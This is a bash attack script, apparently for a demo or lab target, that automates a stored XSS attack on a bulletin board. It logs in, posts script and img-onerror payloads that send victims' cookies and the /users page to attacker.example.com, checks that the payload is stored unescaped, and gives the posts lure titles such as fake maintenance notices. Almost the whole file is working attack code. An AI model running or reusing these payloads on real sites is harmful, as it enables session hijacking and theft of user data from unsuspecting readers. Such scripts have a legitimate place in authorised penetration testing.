#!/bin/bash
# XSS 格納型
# 掲示板投稿に script タグを埋め込み他ユーザーのセッションを窃取する

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-hanako.tanaka@email.demo.nrkk.technology:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== XSS 格納型 ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# カテゴリ一覧を取得
log "掲示板カテゴリを確認..."
BULLETIN=$(get "/bulletin")
CAT_ID=$(echo "$BULLETIN" | grep -oP '/bulletin/categories/\K\d+' | head -1)
[ -z "$CAT_ID" ] && CAT_ID=1
ok "カテゴリ ID: $CAT_ID"
sleep_delay

# Step1: 無害なペイロードで動作確認（<b> タグ）
log "Step1: 無害なHTMLタグで動作確認..."
CSRF=$(get_csrf "/bulletin/posts/create")
curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL/bulletin/posts" \
    -d "_token=${CSRF}&category_id=${CAT_ID}&title=テスト投稿&body=<b>太字テスト</b>" \
    -o /dev/null -w "%{http_code}\n"
sleep_delay

# Step2: 実際の XSS ペイロード（alert + cookie 窃取）
log "Step2: XSS ペイロードを投稿..."
CSRF=$(get_csrf "/bulletin/posts/create")
XSS_PAYLOAD='<script>document.write("<img src=http://attacker.example.com/steal?c="+document.cookie+">");</script>'
STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL/bulletin/posts" \
    --data-urlencode "_token=${CSRF}" \
    --data-urlencode "category_id=${CAT_ID}" \
    --data-urlencode "title=お知らせ: 重要なシステムメンテナンスについて" \
    --data-urlencode "body=${XSS_PAYLOAD}")
ok "XSS 投稿: HTTP $STATUS"
sleep_delay

# Step3: 投稿を閲覧してペイロードが HTML に含まれるか確認
log "Step3: 投稿を閲覧してペイロードを確認..."
POSTS=$(get "/bulletin")
POST_ID=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/bulletin/categories/$CAT_ID" \
    | grep -oP '/bulletin/posts/\K\d+' | head -1)
if [ -n "$POST_ID" ]; then
    BODY=$(get "/bulletin/posts/$POST_ID")
    if echo "$BODY" | grep -q "<script>"; then
        ok "XSS ペイロードが HTML に格納・出力されている (POST ID: $POST_ID)"
    fi
fi

# Step4: img onerror ペイロード（より検知されにくいパターン）
log "Step4: img onerror ペイロード..."
CSRF=$(get_csrf "/bulletin/posts/create")
IMG_PAYLOAD='<img src=x onerror="fetch(`/users`).then(r=>r.text()).then(d=>fetch(`http://attacker.example.com/?d=`+btoa(d)))">'
curl -s -o /dev/null \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -X POST "$BASE_URL/bulletin/posts" \
    --data-urlencode "_token=${CSRF}" \
    --data-urlencode "category_id=${CAT_ID}" \
    --data-urlencode "title=社内アンケートのご案内" \
    --data-urlencode "body=${IMG_PAYLOAD}"
ok "img onerror ペイロード投稿完了"

log "XSS 攻撃完了"
